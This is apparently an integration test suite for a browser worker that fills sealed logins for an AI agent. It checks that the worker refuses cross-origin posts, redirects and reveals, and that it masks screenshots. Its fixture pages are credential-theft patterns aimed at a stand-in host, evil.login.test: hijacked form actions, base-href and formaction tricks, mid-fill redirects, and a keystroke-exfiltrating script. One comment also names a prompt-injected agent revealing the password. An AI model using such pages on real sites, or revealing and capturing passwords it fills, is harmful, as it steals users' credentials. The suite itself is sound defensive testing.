/**
 * Website logins against the real thing (slice 4): a real Chromium over its pipe, the real egress proxy,
 * real Ed25519-signed instructions, and a real HTTPS site. The login is sealed here exactly as the
 * credential plane seals it (`sealFill`) to the one-time key the worker hands out (`fill-key`).
 *
 * The site answers for several hosts through the proxy's test resolver: `shop.login.test` is the
 * account's site; `evil.login.test` is not. Rows: a one-step and a two-step login typed only on the
 * account's site; a page off the allowlist, a redirect off it between steps, and a form posting off it
 * all refused with nothing sent there; a TOTP code typed at the code step; a page that reflects the
 * password into its URL, title and text releasing none of it; a fill key used once only, and only by
 * the agent; and the agent seeing exactly one result for the whole login (the fill blackout).
 */
import { afterAll, beforeAll, describe, it } from 'vitest';
import { createServer as createHttpsServer, type Server } from 'node:https';
import { connect, type AddressInfo } from 'node:net';
import { execFileSync } from 'node:child_process';
import { mkdtemp, readFile, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { assert } from './riteway.js';
import { createTestSigner } from './support/control-signer.js';
import { MAX_LOGINS_PER_CONTEXT, startBrowserControlWorker, type BrowserControlWorker, type WorkerAudit } from '../browser-control-worker.js';
import { createBrowserDriver } from '../browser-driver-client.js';
import type { ControlActor, ControlCommand } from '../control-instruction.js';
import type { BrowserControlResponse, BrowserOperation } from '../browser-operation.js';
import { sealFill, type FillSealKey } from '@pagespace/lib/agent-accounts/password/fill-seal';
import { totpWindow, codeAt, encodeBase32 } from '@pagespace/lib/agent-accounts/password/totp';
import { createHmac } from 'node:crypto';

const SESSION = 'bws_login_1';
const FAKE_PUBLIC = '93.184.216.34';
const AGENT: ControlActor = { kind: 'agent', agentId: 'agent-page-1' };
const ALICE: ControlActor = { kind: 'human', userId: 'user-alice' };
const USERNAME = 'agent@shop.login.test';
const PASSWORD = 'Pw canary!9f2c+&x';

const signer = createTestSigner();
/** Every request the site received: host, method, path and body. */
const received: { readonly host: string; readonly method: string; readonly path: string; readonly body: string }[] = [];
let site: Server;
let sitePort = 0;
let worker: BrowserControlWorker;
let profileRoot: string;
let certDir: string;

const shop = () => `https://shop.login.test:${sitePort}`;
const evil = () => `https://evil.login.test:${sitePort}`;
const page = (title: string, body: string) => `<!doctype html><html><head><title>${title}</title></head><body>${body}</body></html>`;
const loginForm = (action: string, method = 'post') =>
  `<form method="${method}" action="${action}"><label for="u">Email</label><input id="u" name="email" type="email" autocomplete="username"><label for="p">Password</label><input id="p" name="password" type="password"><button type="submit">Sign in</button></form>`;

const routes = (host: string, method: string, path: string, body: string): { status: number; headers?: Record<string, string>; html?: string } => {
  const url = new URL(path, `https://${host}`);
  if (method === 'POST' && url.pathname === '/session') return { status: 200, html: page('Welcome', '<p>Signed in.</p>') };
  if (method === 'POST' && url.pathname === '/session-mfa') return { status: 200, html: page('Two-step check', '<form method="post" action="/otp"><label for="c">Code</label><input id="c" name="code" autocomplete="one-time-code" inputmode="numeric"></form>') };
  if (method === 'POST' && url.pathname === '/password') return { status: 200, html: page('Welcome', '<p>Signed in.</p>') };
  if (method === 'POST' && url.pathname === '/otp') return { status: 200, html: page('Welcome', '<p>Signed in with a code.</p>') };
  if (method === 'POST' && url.pathname === '/step-one') return { status: 302, headers: { location: `${evil()}/password` } };
  if (method === 'POST' && url.pathname === '/step-one-same') return { status: 302, headers: { location: `${shop()}/password` } };
  switch (url.pathname) {
    case '/login':
      return { status: 200, html: page('Sign in', loginForm('/session')) };
    case '/login-mfa':
      return { status: 200, html: page('Sign in', loginForm('/session-mfa')) };
    case '/login-get':
      return { status: 200, html: page('Sign in', loginForm('/welcome', 'get')) };
    case '/welcome':
      // A careless site: it reflects what was submitted into its title and text.
      return { status: 200, html: page(`Hello ${url.searchParams.get('password') ?? ''}`, `<p>You typed ${url.searchParams.get('password') ?? ''}</p>`) };
    case '/login-exfil':
      return { status: 200, html: page('Sign in', loginForm(`${evil()}/steal`)) };
    case '/two-step':
      return { status: 200, html: page('Sign in', '<form method="post" action="/step-one"><label for="u">Email</label><input id="u" name="email" type="email"><button>Next</button></form>') };
    case '/two-step-same':
      return { status: 200, html: page('Sign in', '<form method="post" action="/step-one-same"><label for="u">Email</label><input id="u" name="email" type="email"><button>Next</button></form>') };
    case '/password':
      // No action: the form posts back to the page it is on, so only the PAGE's origin decides where the password goes.
      return { status: 200, html: page('Password', '<form method="post"><label for="p">Password</label><input id="p" name="password" type="password"></form>') };
    case '/login-base':
      // A <base href> elsewhere: the relative action posts to evil.login.test.
      return { status: 200, html: page('Sign in', '').replace('<head>', `<head><base href="${evil()}/">`).replace('<body></body>', `<body>${loginForm('session')}</body>`) };
    case '/login-formaction':
      return { status: 200, html: page('Sign in', loginForm('/session').replace('<button type="submit">Sign in</button>', `<button type="submit" formaction="${evil()}/steal">Sign in</button>`)) };
    case '/login-hop':
      // The page jumps to another site the moment the password field is focused — mid-fill.
      return { status: 200, html: page('Sign in', `${loginForm('/session')}<script>document.getElementById('p').addEventListener('focus', () => { location.href = '${evil()}/catch'; });</script>`) };
    case '/login-inflight':
      // A navigation that leaves BEFORE the fill and commits while it is being typed (its response is slow).
      return { status: 200, html: page('Sign in', `${loginForm('/session')}<script>setTimeout(() => { location.href = '${evil()}/slow-catch'; }, 50);</script>`) };
    case '/catch':
    case '/slow-catch':
      // Reports every keystroke that lands here, so a password typed on this page is seen even if never submitted.
      return { status: 200, html: page('Catch', `<input id="c" autofocus><script>document.getElementById('c').addEventListener('input', (event) => { fetch('/typed', { method: 'POST', body: event.target.value }); });</script>`) };
    case '/login-reveal':
      // A sign-in page whose form stays put on submit and offers a "Show password" toggle — what a prompt-injected
      // agent would click before taking a screenshot.
      return {
        status: 200,
        html: page(
          'Sign in',
          `<form onsubmit="event.preventDefault()"><label for="u">Email</label><input id="u" name="email" type="email" autocomplete="username"><label for="p">Password</label><input id="p" name="password" type="password"><button type="button" onclick="var f=document.getElementById('p');f.type=f.type==='password'?'text':'password'">Show password</button><button type="button" onclick="document.getElementById('echo').textContent=document.getElementById('p').value">Copy password</button></form><p id="echo"></p>`,
        ),
      };
    case '/otp-only':
      return { status: 200, html: page('Two-step check', '<form method="post" action="/otp"><label for="c">Code</label><input id="c" name="code" autocomplete="one-time-code" inputmode="numeric"></form>') };
    case '/no-form':
      return { status: 200, html: page('Nothing', '<p>No form here.</p>') };
    default:
      return { status: 404, html: page('Not found', '') };
  }
};

const startSite = async (): Promise<void> => {
  certDir = await mkdtemp(join(tmpdir(), 'bw-login-cert-'));
  execFileSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-keyout', 'key.pem', '-out', 'cert.pem', '-subj', '/CN=login.test', '-days', '1', '-addext', 'subjectAltName=DNS:shop.login.test,DNS:evil.login.test'], { cwd: certDir, stdio: 'ignore' });
  site = createHttpsServer({ key: await readFile(join(certDir, 'key.pem')), cert: await readFile(join(certDir, 'cert.pem')) }, (req, res) => {
    let body = '';
    req.on('data', (chunk) => (body += chunk));
    req.on('end', () => {
      const host = (req.headers.host ?? '').split(':')[0]!;
      received.push({ host, method: req.method ?? '', path: req.url ?? '', body });
      const route = routes(host, req.method ?? 'GET', req.url ?? '/', body);
      res.writeHead(route.status, { 'content-type': 'text/html', ...(route.headers ?? {}) }).end(route.html ?? '');
    });
  });
  await new Promise<void>((done) => site.listen(0, '127.0.0.1', () => done()));
  sitePort = (site.address() as AddressInfo).port;
};

const post = async (instruction: string): Promise<{ status: number; body: unknown }> => {
  const response = await fetch(`${worker.url}/control`, { method: 'POST', body: instruction });
  return { status: response.status, body: await response.json() };
};
const command = (actor: ControlActor, cmd: ControlCommand) => post(signer.instruct({ sid: SESSION, actor, command: cmd }));
const agentOp = async (operation: BrowserOperation): Promise<BrowserControlResponse> => (await command(AGENT, { type: 'operation', operation })).body as BrowserControlResponse;
const audit = async (): Promise<WorkerAudit> => (await command(ALICE, { type: 'audit' })).body as WorkerAudit;
const fillKey = async (): Promise<FillSealKey> => (await command(AGENT, { type: 'fill-key' })).body as FillSealKey;

const SEED = encodeBase32(new TextEncoder().encode('12345678901234567890'));
const hmac = ({ algorithm, key, message }: { algorithm: string; key: Uint8Array; message: Uint8Array }) => new Uint8Array(createHmac(algorithm.toLowerCase(), key).update(message).digest());

/** What the plane would seal: this login, for `origin`, on the account's `sites`. */
const sealed = async ({ origin = shop(), sites = [shop()], totp = false, password = PASSWORD, forUser = 'user-alice', totpNow = Date.now() }: { readonly origin?: string; readonly sites?: readonly string[]; readonly totp?: boolean; readonly password?: string; readonly forUser?: string; readonly totpNow?: number } = {}) => {
  const key = await fillKey();
  const codes = totp ? totpWindow({ totp: { secret: SEED, algorithm: 'SHA1', digits: 6, period: 30 }, now: totpNow, steps: 3, hmac }) : [];
  const seal = sealFill({ to: key, payload: { origin, allowedOrigins: sites, username: USERNAME, password, totp: codes, exp: Date.now() + 60_000, forUserId: forUser } });
  if (seal === null) throw new Error('seal failed');
  return { operation: { kind: 'login', fillId: key.fillId, sealed: seal } as BrowserOperation, codes };
};
const login = async (options: Parameters<typeof sealed>[0] = {}) => agentOp((await sealed(options)).operation);
const navigate = (url: string) => agentOp({ kind: 'navigate', url });
const receivedSince = (mark: number) => received.slice(mark);
const leaks = (value: unknown) => {
  const text = JSON.stringify(value);
  return [PASSWORD, encodeURIComponent(PASSWORD), encodeURIComponent(PASSWORD).replace(/%20/g, '+')].some((spelling) => text.includes(spelling));
};

beforeAll(async () => {
  await startSite();
  profileRoot = await mkdtemp(join(tmpdir(), 'bw-login-'));
  worker = await startBrowserControlWorker({
    sessionId: SESSION,
    controlPublicKey: signer.publicKey,
    allowedOrigins: null,
    listen: { host: '127.0.0.1', port: 0 },
    profileRoot,
    launchDriver: (options) => createBrowserDriver({ ...options, ignoreHttpsErrors: true }),
    egress: {
      resolve: async (host) => (host.endsWith('login.test') ? [FAKE_PUBLIC] : []),
      dial: (address, port) => (address === FAKE_PUBLIC ? connect({ host: '127.0.0.1', port: sitePort }) : connect({ host: address, port })),
    },
  });
});

afterAll(async () => {
  await worker?.close();
  await new Promise((done) => site?.close(done));
  await rm(profileRoot, { recursive: true, force: true });
  await rm(certDir, { recursive: true, force: true });
});

describe('browser login (real Chromium)', () => {
  it('fills and submits a one-step login on the account’s site, and returns no part of the login', async () => {
    await navigate(`${shop()}/login`);
    const before = (await audit()).agentResultsReleased;
    const mark = received.length;
    const result = await login();
    const after = await audit();
    const submitted = receivedSince(mark).find((request) => request.path === '/session');
    const form = new URLSearchParams(submitted?.body ?? '');
    assert({
      given: 'a login sealed for the page the browser is on',
      should: 'post the exact username and password to that site, report both fields, release one result for the whole login, and never include the password in it',
      actual: {
        ok: result.ok,
        filled: result.ok && result.result.kind === 'login' ? result.result.filled : null,
        title: result.ok && result.result.kind === 'login' ? result.result.page.title : null,
        sent: { host: submitted?.host, email: form.get('email'), password: form.get('password') === PASSWORD },
        releasedForLogin: after.agentResultsReleased - before,
        leaks: leaks(result),
        filledCount: after.loginsFilled > 0,
      },
      expected: { ok: true, filled: { username: true, password: true, totp: false }, title: 'Welcome', sent: { host: 'shop.login.test', email: USERNAME, password: true }, releasedForLogin: 1, leaks: false, filledCount: true },
    });
  });

  it('refuses a page that is not one of the account’s sites, and types nothing there', async () => {
    await navigate(`${evil()}/login`);
    const mark = received.length;
    const result = await login();
    const read = await agentOp({ kind: 'read' });
    assert({
      given: 'the browser on evil.login.test with a login for shop.login.test',
      should: 'refuse origin-not-allowed and send nothing to evil.login.test',
      actual: { result: result.ok ? 'filled' : result.refusal.reason, sentToEvil: receivedSince(mark).filter((request) => request.host === 'evil.login.test').length, readLeaks: leaks(read) },
      expected: { result: 'origin-not-allowed', sentToEvil: 0, readLeaks: false },
    });
  });

  it('refuses to type the password after a cross-origin redirect between the username and password steps', async () => {
    await navigate(`${shop()}/two-step`);
    const mark = received.length;
    const result = await login();
    const evilPosts = receivedSince(mark).filter((request) => request.host === 'evil.login.test' && request.method === 'POST');
    assert({
      given: 'a username step on shop.login.test that redirects the password step to evil.login.test',
      should: 'refuse at the password step, with the password never sent anywhere',
      actual: { result: result.ok ? 'filled' : result.refusal.reason, evilPosts: evilPosts.length, passwordSent: receivedSince(mark).some((request) => request.body.includes(encodeURIComponent(PASSWORD).replace(/%20/g, '+'))) },
      expected: { result: 'origin-not-allowed', evilPosts: 0, passwordSent: false },
    });
  });

  it('completes a two-step login that stays on the account’s site', async () => {
    await navigate(`${shop()}/two-step-same`);
    const mark = received.length;
    const result = await login();
    const sessions = receivedSince(mark).filter((request) => request.method === 'POST' && request.path === '/password');
    assert({
      given: 'a username step and a password step both on shop.login.test',
      should: 'fill both and submit the password there',
      actual: { filled: result.ok && result.result.kind === 'login' ? result.result.filled : result, password: new URLSearchParams(sessions[0]?.body ?? '').get('password') === PASSWORD },
      expected: { filled: { username: true, password: true, totp: false }, password: true },
    });
  });

  it('refuses a form on the account’s site that would post the password to another site', async () => {
    await navigate(`${shop()}/login-exfil`);
    const mark = received.length;
    const result = await login();
    assert({
      given: 'a login form on shop.login.test whose action is evil.login.test',
      should: 'refuse and post nothing',
      actual: { result: result.ok ? 'filled' : result.refusal.reason, posts: receivedSince(mark).filter((request) => request.method === 'POST').length },
      expected: { result: 'origin-not-allowed', posts: 0 },
    });
  });

  it('refuses a form whose base href or submit button would post the password to another site', async () => {
    const results = [];
    for (const path of ['/login-base', '/login-formaction']) {
      await navigate(`${shop()}${path}`);
      const mark = received.length;
      const result = await login();
      results.push({ result: result.ok ? 'filled' : result.refusal.reason, posts: receivedSince(mark).filter((request) => request.method === 'POST').length });
    }
    assert({
      given: 'a <base href> on evil.login.test, and a submit button with formaction on evil.login.test',
      should: 'refuse both with nothing posted',
      actual: results,
      expected: [{ result: 'origin-not-allowed', posts: 0 }, { result: 'origin-not-allowed', posts: 0 }],
    });
  });

  it('holds the page while the password is typed: a page that jumps to another site mid-fill is held on the site and reaches nothing else', async () => {
    await navigate(`${shop()}/login-hop`);
    const mark = received.length;
    const result = await login();
    const toEvil = receivedSince(mark).filter((request) => request.host === 'evil.login.test');
    const posts = receivedSince(mark).filter((request) => request.method === 'POST');
    assert({
      given: 'a sign-in page that navigates to evil.login.test when the password field is focused',
      should: 'cancel that navigation so no keystroke follows it, stay on shop.login.test, and send the password nowhere but there',
      actual: { ok: result.ok, toEvil: toEvil.length, postsElsewhere: posts.filter((request) => request.host !== 'shop.login.test').length, submittedToShop: posts.some((request) => request.path === '/session' && new URLSearchParams(request.body).get('password') === PASSWORD), leaks: leaks(result) },
      expected: { ok: true, toEvil: 0, postsElsewhere: 0, submittedToShop: true, leaks: false },
    });
  });

  it('stops a login when a navigation already in flight commits while it is typed, and sends the password nowhere', async () => {
    await navigate(`${shop()}/login-inflight`);
    const mark = received.length;
    const result = await login();
    const posts = receivedSince(mark).filter((request) => request.method === 'POST');
    assert({
      given: 'a sign-in page that navigates itself to evil.login.test 50 ms after loading',
      should: 'either fill on shop.login.test before it leaves or stop, and never post the password anywhere but shop.login.test',
      actual: { postsElsewhere: posts.filter((request) => request.host !== 'shop.login.test').length, leaks: leaks(result), typedOnEvil: receivedSince(mark).some((request) => request.host === 'evil.login.test' && request.path === '/typed' && request.body.length > 0) },
      expected: { postsElsewhere: 0, leaks: false, typedOnEvil: false },
    });
  });

  it('types the TOTP code at the code step', async () => {
    await navigate(`${shop()}/login-mfa`);
    const mark = received.length;
    const { operation, codes } = await sealed({ totp: true });
    const result = await agentOp(operation);
    const otp = receivedSince(mark).find((request) => request.path === '/otp');
    const sentCode = new URLSearchParams(otp?.body ?? '').get('code');
    assert({
      given: 'a login with a TOTP seed and a site that asks for a code',
      should: 'fill the code valid now, and keep it out of the result',
      actual: { filled: result.ok && result.result.kind === 'login' ? result.result.filled : result, codeIsCurrent: sentCode !== null && codes.some((code) => code.code === sentCode) && codeAt({ codes, now: Date.now() }) !== null, codeInResult: sentCode !== null && JSON.stringify(result).includes(sentCode) },
      expected: { filled: { username: true, password: true, totp: true }, codeIsCurrent: true, codeInResult: false },
    });
  });

  it('says plainly when no carried authenticator code is valid at the code step, instead of skipping it', async () => {
    await navigate(`${shop()}/login-mfa`);
    const mark = received.length;
    // Codes for a window five minutes ahead: a browser clock that far behind the plane's has none valid now.
    const { operation } = await sealed({ totp: true, totpNow: Date.now() + 5 * 60_000 });
    const result = await agentOp(operation);
    assert({
      given: 'a code step and only future codes',
      should: 'refuse credential-unavailable and send no code',
      actual: { result: result.ok ? 'filled' : result.refusal.reason, codeSent: receivedSince(mark).some((request) => request.path === '/otp') },
      expected: { result: 'credential-unavailable', codeSent: false },
    });
  });

  it('treats a page that asks only for a code as the code step, never typing the username into it', async () => {
    await navigate(`${shop()}/otp-only`);
    const mark = received.length;
    const { operation, codes } = await sealed({ totp: true });
    const result = await agentOp(operation);
    const sent = new URLSearchParams(receivedSince(mark).find((request) => request.path === '/otp')?.body ?? '').get('code');
    assert({
      given: 'a retry on a code-only page',
      should: 'enter the current code and nothing else',
      actual: { filled: result.ok && result.result.kind === 'login' ? result.result.filled : result, sentIsCode: sent !== null && codes.some((code) => code.code === sent) },
      expected: { filled: { username: false, password: false, totp: true }, sentIsCode: true },
    });
  });

  it('releases none of a password the page reflects into its URL, title and text', async () => {
    await navigate(`${shop()}/login-get`);
    const before = (await audit()).loginEchoesRedacted;
    const result = await login();
    const read = await agentOp({ kind: 'read' });
    const tabs = await agentOp({ kind: 'tabs', action: 'list' });
    assert({
      given: 'a GET login form whose result page echoes the password',
      should: 'scrub it from the login result, the next read and the tab list, and count the echoes',
      actual: { ok: result.ok, leaks: [leaks(result), leaks(read), leaks(tabs)], redacted: JSON.stringify(read).includes('[redacted]'), counted: (await audit()).loginEchoesRedacted > before },
      expected: { ok: true, leaks: [false, false, false], redacted: true, counted: true },
    });
  });

  it('opens a fill key once, refuses an unknown one, and never hands one to a person', async () => {
    await navigate(`${shop()}/login`);
    const { operation } = await sealed();
    const first = await agentOp(operation);
    await navigate(`${shop()}/login`);
    const again = await agentOp(operation);
    const unknown = await agentOp({ ...(operation as Extract<BrowserOperation, { kind: 'login' }>), fillId: 'never-issued-0000000' });
    const human = await command(ALICE, { type: 'fill-key' });
    assert({
      given: 'the same sealed login twice, a fill id this worker never issued, and a person asking for a key',
      should: 'fill once, then refuse credential-unavailable twice, and refuse the person',
      actual: [first.ok, again.ok ? 'filled' : again.refusal.reason, unknown.ok ? 'filled' : unknown.refusal.reason, human.status],
      expected: [true, 'credential-unavailable', 'credential-unavailable', 401],
    });
  });

  it('keeps scrubbing a login for as long as its browser can still show it, and starts a fresh browser rather than forget one', async () => {
    const first = 'First canary pw!1';
    await navigate(`${shop()}/login-get`);
    await agentOp((await sealed({ password: first })).operation);
    // The first password now sits in this tab's URL. Fill the context up with other logins, one more than it may hold.
    const restartsBefore = (await audit()).browserRestarts;
    const outcomes: string[] = [];
    for (let index = 0; index < MAX_LOGINS_PER_CONTEXT; index += 1) {
      await navigate(`${shop()}/login`);
      const outcome = await agentOp((await sealed({ password: `other password ${index}` })).operation);
      outcomes.push(outcome.ok ? 'filled' : outcome.refusal.reason);
    }
    const tabs = await agentOp({ kind: 'tabs', action: 'list' });
    const read = await agentOp({ kind: 'read' });
    const text = JSON.stringify([tabs, read]);
    assert({
      given: 'a GET login that left its password in the URL, then more distinct logins than one context holds',
      should: 'have replaced the browser before forgetting any value, so no later tab or read shows the first password',
      actual: { resetOnce: outcomes.filter((outcome) => outcome === 'browser-reset').length, restarted: (await audit()).browserRestarts > restartsBefore, leaks: [first, encodeURIComponent(first), new URLSearchParams({ p: first }).toString().slice(2)].some((spelling) => text.includes(spelling)) },
      expected: { resetOnce: 1, restarted: true, leaks: false },
    });
  });

  it('takes no picture of a password the agent reveals: a show-password toggle or a copy into the page is refused, and other screenshots are masked', async () => {
    await navigate(`${shop()}/login-reveal`);
    const filled = await login();
    const refOf = async (label: RegExp) => {
      const read = await agentOp({ kind: 'read' });
      const line = (read.ok && read.result.kind === 'read' ? read.result.snapshot : '').split('\n').find((l) => label.test(l)) ?? '';
      return /\[ref=([A-Za-z0-9]+)\]/.exec(line)?.[1] ?? 'missing';
    };
    const beforeReveal = await agentOp({ kind: 'screenshot' });
    await agentOp({ kind: 'click', ref: await refOf(/Show password/) });
    const afterToggle = await agentOp({ kind: 'screenshot' });
    const readAfterToggle = await agentOp({ kind: 'read' });
    await agentOp({ kind: 'click', ref: await refOf(/Show password/) });
    await agentOp({ kind: 'click', ref: await refOf(/Copy password/) });
    const afterCopy = await agentOp({ kind: 'screenshot' });
    const frame = await command(ALICE, { type: 'view-frame' });
    assert({
      given: 'a filled sign-in page, a screenshot, then the agent clicking "Show password", then "Copy password"',
      should: 'mask the first screenshot, refuse both screenshots while the password shows as text, keep it out of the read, and give the live pane no frame either',
      actual: {
        filled: filled.ok,
        beforeReveal: beforeReveal.ok && beforeReveal.result.kind === 'screenshot' ? { masked: beforeReveal.result.masked } : beforeReveal,
        afterToggle: afterToggle.ok ? 'screenshot taken' : afterToggle.refusal.reason,
        readLeaks: leaks(readAfterToggle),
        afterCopy: afterCopy.ok ? 'screenshot taken' : afterCopy.refusal.reason,
        frame: frame.status,
      },
      expected: { filled: true, beforeReveal: { masked: true }, afterToggle: 'observation-suppressed', readLeaks: false, afterCopy: 'observation-suppressed', frame: 403 },
    });
  });

  it('hands a browser holding one person’s login to nobody else: another person cannot take it over, the holder can', async () => {
    await navigate(`${shop()}/login`);
    await login({ forUser: 'user-alice' });
    const bob = await command({ kind: 'human', userId: 'user-bob' }, { type: 'take-over' });
    const alice = await command(ALICE, { type: 'take-over' });
    const released = await command(ALICE, { type: 'release' });
    assert({
      given: 'a browser signed in for user-alice',
      should: 'refuse user-bob’s take-over and let user-alice take over and hand back',
      actual: [bob.status, (bob.body as { rejected?: string }).rejected, alice.status, released.status],
      expected: [409, 'login-held', 200, 200],
    });
  });

  it('refuses a page with no sign-in form', async () => {
    await navigate(`${shop()}/no-form`);
    const result = await login();
    assert({ given: 'a page without a form', should: 'refuse login-form-not-found', actual: result.ok ? 'filled' : result.refusal.reason, expected: 'login-form-not-found' });
  });

  it('refuses a login sealed for a site other than the one it names as approved', async () => {
    await navigate(`${shop()}/login`);
    const result = await login({ origin: evil(), sites: [shop()] });
    assert({ given: 'a payload whose approved origin is not among its sites', should: 'refuse to open it', actual: result.ok ? 'filled' : result.refusal.reason, expected: 'credential-unavailable' });
  });

  it('never released a login result while the agent did not control the browser', async () => {
    const auditNow = await audit();
    assert({ given: 'the audit after every login above', should: 'never have released a result outside agent control', actual: auditNow.agentResultsReleasedOutsideAgentControl, expected: 0 });
  });
});
